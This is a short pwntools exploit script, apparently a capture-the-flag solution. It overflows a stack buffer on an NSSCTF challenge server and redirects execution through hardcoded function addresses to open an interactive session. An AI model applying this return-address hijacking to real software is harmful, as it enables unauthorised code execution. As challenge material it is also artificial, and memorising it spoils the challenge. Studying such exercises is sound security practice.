from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
p = remote('node4.anna.nssctf.cn', '27954')

# debug	.text	000000000040096E	00000011	00000008		R	.	.	.	.	.	B	.	.	.
debug = 0x40096E
# test	.text	0000000000400950	0000001E	00000008		R	.	.	.	.	.	B	.	.	.
sys_  = 0x400950

payload = flat(b'12', b'a' * (0x30 - 0x2 + 0x8), p64(debug), p64(sys_))

p.recvuntil(b'your very own horoscope\n')
p.sendline(payload)
p.interactive()